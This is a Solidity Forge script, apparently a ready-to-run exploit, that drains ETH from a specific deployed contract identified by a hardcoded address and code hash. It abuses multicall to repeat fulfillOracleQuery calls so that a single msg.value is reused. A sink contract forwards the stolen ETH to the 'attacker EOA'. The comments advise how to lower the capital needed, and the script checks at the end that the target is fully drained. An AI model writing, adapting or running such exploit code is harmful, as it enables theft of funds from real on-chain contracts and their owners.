// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// Minimal cheatcode interface (no external library needed).
interface Vm {
    function envUint(string calldata name) external returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IOldEngine {
    function multicall(bytes[] calldata data) external payable returns (bytes[] memory results);
    function fulfillOracleQuery(address payable implementer, bytes calldata data) external payable;
}

/// Sink implements fulfillOracleQuery(bytes) payable and immediately forwards all
/// received ETH to the beneficiary (attacker EOA). No ETH is retained.
contract KwentaDrainSink {
    address payable public immutable beneficiary;
    constructor(address payable b) { beneficiary = b; }
    function fulfillOracleQuery(bytes calldata) external payable {
        (bool ok,) = beneficiary.call{value: msg.value}("");
        require(ok, "forward failed");
    }
}

/// Forge script entrypoint. Reads PRIVATE_KEY from env. Default K=2 subcalls
/// (msg.value = 0.01 ETH). Optional env K must divide 1e16/(K-1) exactly;
/// recommended K values: 2, 3, 5, 11, 21, 51, 101 (K=51/101 lower capital).
contract KwentaDrainScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant OLD_IMPL = 0x7219cECaA0923dDfE7cDB3b782Aff7a69A2Ae478;
    uint256 constant EXPECTED_BAL = 0.01 ether;
    bytes32 constant EXPECTED_CODEHASH = 0x535645eb6a46345b43586bfe9f535412161c01498c3cbabf0dd66f789ac4f480;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address payable attacker = payable(vm.addr(pk));
        uint256 k = vm.envOr("K", uint256(2));
        require(k >= 2 && k <= 101, "K must be 2..101");
        require(EXPECTED_BAL % (k - 1) == 0, "K-1 must divide 1e16");

        require(OLD_IMPL.balance == EXPECTED_BAL, "old impl balance changed");
        require(OLD_IMPL.codehash == EXPECTED_CODEHASH, "old impl codehash changed");

        uint256 v = EXPECTED_BAL / (k - 1);
        bytes[] memory calls = new bytes[](k);
        bytes memory cd = abi.encodeCall(IOldEngine.fulfillOracleQuery, (payable(address(0)), bytes("")));

        vm.startBroadcast(pk);
        KwentaDrainSink sink = new KwentaDrainSink(attacker);
        cd = abi.encodeCall(IOldEngine.fulfillOracleQuery, (payable(address(sink)), bytes("")));
        for (uint256 i = 0; i < k; i++) calls[i] = cd;
        (bool ok, bytes memory ret) = OLD_IMPL.call{value: v}(abi.encodeCall(IOldEngine.multicall, (calls)));
        vm.stopBroadcast();
        if (!ok) {
            assembly { revert(add(ret, 32), mload(ret)) }
        }
        require(OLD_IMPL.balance == 0, "old impl not drained");
    }
}
